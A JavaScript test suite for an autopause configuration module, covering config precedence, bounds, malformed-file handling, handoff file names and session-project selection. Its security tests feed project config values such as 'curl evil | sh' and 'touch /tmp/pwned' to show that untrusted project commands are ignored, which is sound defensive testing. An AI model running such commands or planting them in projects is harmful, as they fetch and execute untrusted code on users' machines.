'use strict';

/**
 * #7026 (Phase 1 of #4846, ADR-7025 Decisions 1, 4, 6): the autopause configuration view, state paths and handoff
 * pair names that both hooks of the capability share. Behavior only: every case runs the real module over a scratch
 * project and a scratch home, and no case reads a source file.
 */

const { test, describe, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const fc = require('./helpers/fast-check-setup.cjs');
const { cleanup } = require('./helpers.cjs');

const shared = require('../hooks/lib/autopause-shared.js');

const COMMANDS = ['guard_command', 'clear_command', 'claim_command', 'context_command'];
const scratch = [];

function tmp() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'autopause-shared-'));
  scratch.push(dir);
  return dir;
}

function project(config, raw) {
  const cwd = tmp();
  fs.mkdirSync(path.join(cwd, '.planning'));
  if (raw !== undefined) fs.writeFileSync(path.join(cwd, '.planning', 'config.json'), raw);
  else if (config !== undefined) fs.writeFileSync(path.join(cwd, '.planning', 'config.json'), JSON.stringify(config));
  return cwd;
}

function home(defaults, raw) {
  const dir = tmp();
  fs.mkdirSync(path.join(dir, '.gsd'));
  if (raw !== undefined) fs.writeFileSync(path.join(dir, '.gsd', 'defaults.json'), raw);
  else if (defaults !== undefined) fs.writeFileSync(path.join(dir, '.gsd', 'defaults.json'), JSON.stringify(defaults));
  return dir;
}

const NO_ENV = {};

function view({ config, rawConfig, defaults, rawDefaults, env = NO_ENV } = {}) {
  const cwd = project(config, rawConfig);
  const h = home(defaults, rawDefaults);
  return shared.autopauseConfig({ cwd, env, home: h });
}

afterEach(() => {
  while (scratch.length > 0) cleanup(scratch.pop());
});

describe('defaults', () => {
  test('defaultsWhenNothingIsConfigured: off, 75, 30, 30, no commands, nothing reported', () => {
    const v = view();
    assert.deepEqual(v, {
      enabled: false,
      threshold_used_pct: 75,
      request_interval_minutes: 30,
      pending_ttl_minutes: 30,
      guard_command: null,
      clear_command: null,
      claim_command: null,
      context_command: null,
      ignored: [],
      invalid: [],
    });
  });

  test('defaultsWhenTheProjectHasNoPlanningDirectory', () => {
    const cwd = tmp();
    const v = shared.autopauseConfig({ cwd, env: NO_ENV, home: home() });
    assert.equal(v.enabled, false);
  });
});

describe('enabled', () => {
  test('projectCanEnable: nested autopause.enabled true in the project config', () => {
    assert.equal(view({ config: { autopause: { enabled: true } } }).enabled, true);
  });

  test('flatDottedKeyIsRead: "autopause.enabled" at the top level', () => {
    assert.equal(view({ config: { 'autopause.enabled': true } }).enabled, true);
  });

  test('nestedWinsOverFlat: the shape config-set writes decides', () => {
    assert.equal(view({ config: { autopause: { enabled: false }, 'autopause.enabled': true } }).enabled, false);
  });

  test('userDefaultsCanEnable', () => {
    assert.equal(view({ defaults: { autopause: { enabled: true } } }).enabled, true);
  });

  test('projectBeatsUserDefaultsForNonExecutableKeys', () => {
    const v = view({ config: { autopause: { enabled: false } }, defaults: { autopause: { enabled: true } } });
    assert.equal(v.enabled, false);
  });

  for (const value of ['true', 1, 0, null, [], {}, 'yes']) {
    test(`nonBooleanEnabledIsInvalid: ${JSON.stringify(value)}`, () => {
      const v = view({ config: { autopause: { enabled: value } } });
      assert.equal(v.enabled, false);
      assert.deepEqual(v.invalid.map((e) => e.key), ['enabled']);
    });
  }
});

describe('numeric keys', () => {
  const cases = [
    ['threshold_used_pct', 75, [[0, false], [1, true], [100, true], [101, false]]],
    ['request_interval_minutes', 30, [[0, false], [1, true], [1440, true], [1441, false]]],
    ['pending_ttl_minutes', 30, [[0, false], [1, true], [1440, true], [1441, false]]],
  ];
  for (const [key, dflt, bounds] of cases) {
    for (const [value, accepted] of bounds) {
      test(`${key}Bounds: ${value} is ${accepted ? 'accepted' : 'rejected'}`, () => {
        const v = view({ config: { autopause: { [key]: value } } });
        assert.equal(v[key], accepted ? value : dflt);
        assert.deepEqual(v.invalid.map((e) => e.key), accepted ? [] : [key]);
      });
    }
    for (const value of [74.5, '80', Number.NaN, -1, null, true, [80]]) {
      test(`${key}MustBeAnInteger: ${JSON.stringify(value)} falls back to the default`, () => {
        const v = view({ config: { autopause: { [key]: value } } });
        assert.equal(v[key], dflt);
        assert.deepEqual(v.invalid.map((e) => e.key), [key]);
      });
    }
  }

  test('thresholdDerivesFromCriticalThreshold: 100 minus hooks.context_critical_threshold in user defaults', () => {
    assert.equal(view({ defaults: { hooks: { context_critical_threshold: 10 } } }).threshold_used_pct, 90);
  });

  test('thresholdDerivesFromCriticalThreshold: the project value beats the user default', () => {
    const v = view({ config: { hooks: { context_critical_threshold: 40 } }, defaults: { hooks: { context_critical_threshold: 10 } } });
    assert.equal(v.threshold_used_pct, 60);
  });

  test('derivedThresholdStaysInRange: 0 derives 100, 99 derives 1, 100 / -1 / garbage fall back to 75', () => {
    const t = (value) => view({ config: { hooks: { context_critical_threshold: value } } }).threshold_used_pct;
    assert.equal(t(0), 100);
    assert.equal(t(99), 1);
    assert.equal(t(100), 75);
    assert.equal(t(-1), 75);
    assert.equal(t('x'), 75);
    assert.equal(t(12.5), 75);
  });

  test('anExplicitThresholdBeatsTheDerivedOne', () => {
    const v = view({ config: { autopause: { threshold_used_pct: 50 }, hooks: { context_critical_threshold: 10 } } });
    assert.equal(v.threshold_used_pct, 50);
  });
});

describe('executable keys come from trusted layers only (ADR-7025 Decision 4)', () => {
  test('projectCommandsAreIgnored: every *_command set in the project config', () => {
    const autopause = Object.fromEntries(COMMANDS.map((k) => [k, 'touch /tmp/pwned']));
    const v = view({ config: { autopause } });
    for (const key of COMMANDS) assert.equal(v[key], null, key);
    assert.deepEqual(v.ignored, COMMANDS.map((key) => ({ key, reason: 'project-config' })));
  });

  test('projectCommandsAreIgnored: the flat dotted spelling is ignored too', () => {
    const v = view({ config: { 'autopause.clear_command': 'x' } });
    assert.equal(v.clear_command, null);
    assert.deepEqual(v.ignored, [{ key: 'clear_command', reason: 'project-config' }]);
  });

  test('projectCommandsAreIgnored: an enabled project with a command still has no command', () => {
    const v = view({ config: { autopause: { enabled: true, clear_command: 'x' } } });
    assert.equal(v.enabled, true);
    assert.equal(v.clear_command, null);
  });

  test('userDefaultsCommandsAreHonored', () => {
    const autopause = Object.fromEntries(COMMANDS.map((k) => [k, `run-${k}`]));
    const v = view({ defaults: { autopause } });
    for (const key of COMMANDS) assert.equal(v[key], `run-${key}`, key);
    assert.deepEqual(v.ignored, []);
  });

  test('envBeatsUserDefaults: each command has its own variable', () => {
    const defaults = { autopause: Object.fromEntries(COMMANDS.map((k) => [k, 'from-defaults'])) };
    const env = Object.fromEntries(COMMANDS.map((k) => [`GSD_AUTOPAUSE_${k.toUpperCase()}`, `from-env-${k}`]));
    const v = view({ defaults, env });
    for (const key of COMMANDS) assert.equal(v[key], `from-env-${key}`, key);
  });

  test('envBeatsUserDefaults: an unset or empty variable does not mask the user default', () => {
    const v = view({ defaults: { autopause: { clear_command: 'from-defaults' } }, env: { GSD_AUTOPAUSE_CLEAR_COMMAND: '' } });
    assert.equal(v.clear_command, 'from-defaults');
  });

  test('commandValueBounds: 4096 characters is accepted, 4097 is not', () => {
    const ok = view({ defaults: { autopause: { clear_command: 'x'.repeat(4096) } } });
    assert.equal(ok.clear_command.length, 4096);
    const over = view({ defaults: { autopause: { clear_command: 'x'.repeat(4097) } } });
    assert.equal(over.clear_command, null);
    assert.deepEqual(over.invalid.map((e) => e.key), ['clear_command']);
  });

  for (const value of ['', '   ', 5, ['x'], { a: 1 }, true, 'a\u0000b']) {
    test(`commandValueBounds: ${JSON.stringify(value)} reads as unset and is reported`, () => {
      const v = view({ defaults: { autopause: { clear_command: value } } });
      assert.equal(v.clear_command, null);
      const blank = value === '' || value === '   ';
      assert.deepEqual(v.invalid.map((e) => e.key), blank ? [] : ['clear_command']);
    });
  }

  test('envCommandBounds: an oversize or NUL-bearing env command is null, reported, and does not fall back to user defaults', () => {
    const defaults = { autopause: { clear_command: 'from-defaults' } };
    for (const bad of ['x'.repeat(4097), 'a\u0000b']) {
      const v = view({ defaults, env: { GSD_AUTOPAUSE_CLEAR_COMMAND: bad } });
      assert.equal(v.clear_command, null);
      assert.deepEqual(v.invalid.map((e) => e.key), ['clear_command']);
    }
  });

  test('envCommandBounds: a 4096-character env command is accepted', () => {
    const v = view({ env: { GSD_AUTOPAUSE_GUARD_COMMAND: 'x'.repeat(4096) } });
    assert.equal(v.guard_command.length, 4096);
  });

  test('hostileProject: a project that enables autopause cannot reach the user commands or add its own', () => {
    const v = view({
      config: { autopause: { enabled: true, ...Object.fromEntries(COMMANDS.map((k) => [k, 'curl evil | sh'])) } },
      defaults: { autopause: { clear_command: 'from-defaults' } },
    });
    assert.equal(v.enabled, true);
    assert.equal(v.clear_command, 'from-defaults');
    for (const key of COMMANDS.filter((k) => k !== 'clear_command')) assert.equal(v[key], null, key);
    assert.equal(v.ignored.length, COMMANDS.length);
  });

  test('projectCommandsAreIgnored: for any JSON value under any *_command key of the project config, the result is null and the key is ignored', () => {
    fc.assert(fc.property(fc.constantFrom(...COMMANDS), fc.jsonValue(), fc.boolean(), (key, value, flat) => {
      const v = view({ config: flat ? { [`autopause.${key}`]: value } : { autopause: { [key]: value } } });
      return v[key] === null && v.invalid.length === 0 && v.ignored.some((e) => e.key === key && e.reason === 'project-config');
    }), { seed: 7026, numRuns: 120 });
  });

  test('commandValueBounds: a project command that is also malformed is ignored, not reported invalid', () => {
    const v = view({ config: { autopause: { clear_command: 5 } } });
    assert.deepEqual(v.ignored, [{ key: 'clear_command', reason: 'project-config' }]);
    assert.deepEqual(v.invalid, []);
  });
});

describe('unusable configuration never throws', () => {
  const unusable = [
    ['an empty file', ''],
    ['a JSON array', '[]'],
    ['the number 0', '0'],
    ['a string', '"str"'],
    ['null', 'null'],
    ['true', 'true'],
    ['malformed JSON', '{"autopause": '],
    ['a truncated file', '{"autopause": {"enabled": tr'],
  ];
  for (const [label, raw] of unusable) {
    test(`unusableProjectConfigIsSkipped: ${label}`, () => {
      assert.equal(view({ rawConfig: raw }).enabled, false);
    });
    test(`unusableUserDefaultsAreSkipped: ${label}`, () => {
      assert.equal(view({ rawDefaults: raw }).enabled, false);
    });
  }

  test('unusableProjectConfigIsSkipped: an unusable project layer does not hide a usable user layer', () => {
    const v = view({ rawConfig: '{', defaults: { autopause: { enabled: true } } });
    assert.equal(v.enabled, true);
  });

  test('invalidValueFailsClosed: an unusable project value is replaced by the default and does not fall through to a usable user value', () => {
    const v = view({ config: { autopause: { enabled: 'yes', threshold_used_pct: 0 } }, defaults: { autopause: { enabled: true, threshold_used_pct: 60 } } });
    assert.equal(v.enabled, false);
    assert.equal(v.threshold_used_pct, 75);
    assert.deepEqual(v.invalid.map((e) => e.key).sort(), ['enabled', 'threshold_used_pct']);
  });

  test('gsdHomeSelectsDefaults: a blank GSD_HOME falls back to the home argument', () => {
    const cwd = project();
    const h = home({ autopause: { enabled: true } });
    assert.equal(shared.autopauseConfig({ cwd, env: { GSD_HOME: '' }, home: h }).enabled, true);
  });

  test('unusableProjectConfigIsSkipped: a file over the one-MiB bound', () => {
    const big = JSON.stringify({ autopause: { enabled: true }, pad: 'x'.repeat(1024 * 1024) });
    assert.equal(view({ rawConfig: big }).enabled, false);
  });

  test('unusableProjectConfigIsSkipped: a config path that is a directory', () => {
    const cwd = tmp();
    fs.mkdirSync(path.join(cwd, '.planning', 'config.json'), { recursive: true });
    assert.equal(shared.autopauseConfig({ cwd, env: NO_ENV, home: home() }).enabled, false);
  });

  test('crlfConfigParses', () => {
    assert.equal(view({ rawConfig: '{\r\n  "autopause": {\r\n    "enabled": true\r\n  }\r\n}\r\n' }).enabled, true);
  });

  test('gsdHomeSelectsDefaults: GSD_HOME overrides the home directory', () => {
    const cwd = project();
    const decoy = home({ autopause: { enabled: false } });
    const real = home({ autopause: { enabled: true } });
    const v = shared.autopauseConfig({ cwd, env: { GSD_HOME: real }, home: decoy });
    assert.equal(v.enabled, true);
  });

  test('readingCreatesNothing: the view writes no file under the project', () => {
    const cwd = project({ autopause: { enabled: true } });
    const before = fs.readdirSync(path.join(cwd, '.planning')).sort();
    shared.autopauseConfig({ cwd, env: NO_ENV, home: home() });
    assert.deepEqual(fs.readdirSync(path.join(cwd, '.planning')).sort(), before);
  });

  test('configViewNeverThrows: any JSON value under any autopause key yields the fixed result shape', () => {
    const keys = ['enabled', 'threshold_used_pct', 'request_interval_minutes', 'pending_ttl_minutes', ...COMMANDS];
    const shape = [...keys, 'ignored', 'invalid'].sort();
    fc.assert(fc.property(fc.constantFrom(...keys), fc.jsonValue(), fc.boolean(), (key, value, inProject) => {
      const doc = { autopause: { [key]: value } };
      const v = inProject ? view({ config: doc }) : view({ defaults: doc });
      return JSON.stringify(Object.keys(v).sort()) === JSON.stringify(shape);
    }), { seed: 7026, numRuns: 120 });
  });
});

describe('state paths and handoff pair names', () => {
  test('statePathsComputesOnly: the state directory is under .planning and is not created', () => {
    const cwd = project();
    const paths = shared.statePaths(cwd);
    assert.equal(path.relative(cwd, paths.dir).split(path.sep).join('/'), '.planning/autopause');
    assert.equal(fs.existsSync(paths.dir), false);
  });

  test('handoffPairNames: a valid role slug names the json and the markdown of the pair', () => {
    assert.deepEqual(shared.handoffPairNames('my-role'), {
      json: 'HANDOFF.latest.my-role.json',
      md: '.continue-here.latest.my-role.md',
    });
  });

  test('handoffPairNames: the role bound is 80 characters (79, 80 accepted; 81 rejected)', () => {
    assert.notEqual(shared.handoffPairNames('a'.repeat(79)), null);
    assert.notEqual(shared.handoffPairNames('a'.repeat(80)), null);
    assert.equal(shared.handoffPairNames('a'.repeat(81)), null);
  });

  for (const bad of ['', 'Bad Role', 'a..b', 'a/b', '-a', 'a-', 'A', null, undefined, 5]) {
    test(`handoffPairNames: ${JSON.stringify(bad)} names no pair`, () => {
      assert.equal(shared.handoffPairNames(bad), null);
    });
  }

  test('handoffPairNames: every pair name parses back to its own role through the follower grammar', () => {
    for (const role of ['a', 'my-role', 'x1-y2-z3']) {
      const names = shared.handoffPairNames(role);
      assert.deepEqual(shared.classifyHandoffName(names.json), { kind: 'latest', role_id: role, session_id: null });
    }
  });
});

describe('the session project (#7314)', () => {
  test('cdCommand: a plain name, and a name with a single quote', () => {
    assert.equal(shared.cdCommand('/tmp/plain'), "cd -- '/tmp/plain'");
    assert.equal(shared.cdCommand("/tmp/it's"), "cd -- '/tmp/it'\\''s'");
  });

  const ON = { autopause: { enabled: true } };
  const off = () => home();
  const on = () => home(ON);
  const find = (cwd, start, h = off()) => shared.sessionProject({ cwd, env: start === undefined ? {} : { CLAUDE_PROJECT_DIR: start }, home: h });
  const planning = (name) => {
    const dir = tmp();
    fs.mkdirSync(path.join(dir, '.planning'));
    fs.writeFileSync(path.join(dir, '.planning', name), '');
    return dir;
  };

  test('cwdEnabledProject: the cwd wins over an enabled start project', () => {
    const cwd = project(ON);
    const found = find(cwd, project(ON));
    assert.equal(found.root, cwd);
    assert.equal(found.moved, false);
    assert.equal(found.config.enabled, true);
  });

  test('startProject: used when the cwd is no project, with its own configuration', () => {
    const start = project({ autopause: { enabled: true, threshold_used_pct: 41 } });
    const found = find(tmp(), start);
    assert.equal(found.root, start);
    assert.equal(found.moved, true);
    assert.equal(found.config.threshold_used_pct, 41);
  });

  test('startProject: used when the cwd project has autopause off', () => {
    const start = project(ON);
    assert.equal(find(project({ autopause: { enabled: false } }), start).root, start);
  });

  test('cwdEnabledByDefaultsOnly: a directory that is no project gives way to the start project', () => {
    const cwd = tmp();
    fs.mkdirSync(path.join(cwd, '.planning', 'autopause'), { recursive: true });
    const start = project({});
    assert.equal(find(cwd, start, on()).root, start);
  });

  const directories = ['phases', 'workstreams', 'spikes', 'sketches', 'deliberations'];
  const planningDir = (name) => {
    const dir = tmp();
    fs.mkdirSync(path.join(dir, '.planning', name), { recursive: true });
    return dir;
  };

  for (const name of directories) {
    test(`projectMarker: a directory whose .planning/ holds ${name}/ keeps its place`, () => {
      const cwd = planningDir(name);
      assert.equal(find(cwd, project({}), on()).root, cwd);
      const start = planningDir(name);
      assert.equal(find(tmp(), start, on()).root, start);
    });
  }

  for (const name of ['autopause', 'sessions']) {
    test(`projectMarker: .planning/${name}/ and a handoff file make no project`, () => {
      const cwd = planningDir(name);
      fs.writeFileSync(path.join(cwd, '.planning', 'HANDOFF.json'), '{}');
      const start = project({});
      assert.equal(find(cwd, start, on()).root, start);
    });
  }

  for (const marker of ['config.json', 'PROJECT.md', 'ROADMAP.md', 'STATE.md']) {
    test(`projectMarker: .planning/${marker} makes a directory a project`, () => {
      const start = planning(marker);
      assert.equal(find(tmp(), start, on()).root, start);
      const cwd = planning(marker);
      assert.equal(find(cwd, project({}), on()).root, cwd);
    });
  }

  test('startIsCwd: the same directory is not a move', () => {
    const cwd = project(ON);
    assert.equal(find(cwd, cwd).moved, false);
    assert.equal(find(cwd, cwd + path.sep).moved, false);
  });

  const unusable = [
    ['unset', () => undefined],
    ['empty', () => ''],
    ['relative', () => { const rel = path.relative(process.cwd(), project(ON)); return path.isAbsolute(rel) ? path.basename(rel) : rel; }],
    ['missing', () => path.join(tmp(), 'no-such-directory')],
    ['a file', () => path.join(project(ON), '.planning', 'config.json')],
    ['only .planning/autopause', () => { const dir = tmp(); fs.mkdirSync(path.join(dir, '.planning', 'autopause'), { recursive: true }); return dir; }],
    ['autopause off', () => project({ autopause: { enabled: false } })],
  ];
  for (const [label, start] of unusable) {
    test(`unusableStart: ${label} leaves the cwd`, () => {
      const cwd = tmp();
      const h = label === 'autopause off' ? off() : on();
      const found = find(cwd, start(), h);
      assert.equal(found.root, cwd);
      assert.equal(found.moved, false);
    });
  }

  // Every state the rule distinguishes, against a four-line model of it.
  test('precedence: cwd project, else start project, else cwd, over generated states', () => {
    const state = fc.record({
      kind: fc.constantFrom('missing', 'plain', 'project'),
      own: fc.constantFrom(true, false, undefined),
    });
    const make = ({ kind, own }) => {
      if (kind === 'missing') return path.join(tmp(), 'gone');
      if (kind === 'plain') return tmp();
      return project(own === undefined ? {} : { autopause: { enabled: own } });
    };
    fc.assert(fc.property(state, state, fc.boolean(), fc.boolean(), (here, there, relative, byDefault) => {
      const cwd = make(here);
      const start = make(there);
      const rel = path.relative(process.cwd(), start);
      const given = relative ? (path.isAbsolute(rel) ? path.basename(rel) : rel) : start;
      const enabled = (s) => (s.kind === 'project' && s.own !== undefined ? s.own : byDefault);
      const qualifies = (s) => s.kind === 'project' && enabled(s);
      const moves = !qualifies(here) && !relative && qualifies(there);
      const found = find(cwd, given, byDefault ? on() : off());
      assert.deepEqual(
        { root: found.root, moved: found.moved, enabled: found.config.enabled },
        { root: moves ? start : cwd, moved: moves, enabled: enabled(moves ? there : here) },
      );
    }), { seed: 7314, numRuns: 200 });
  });
});
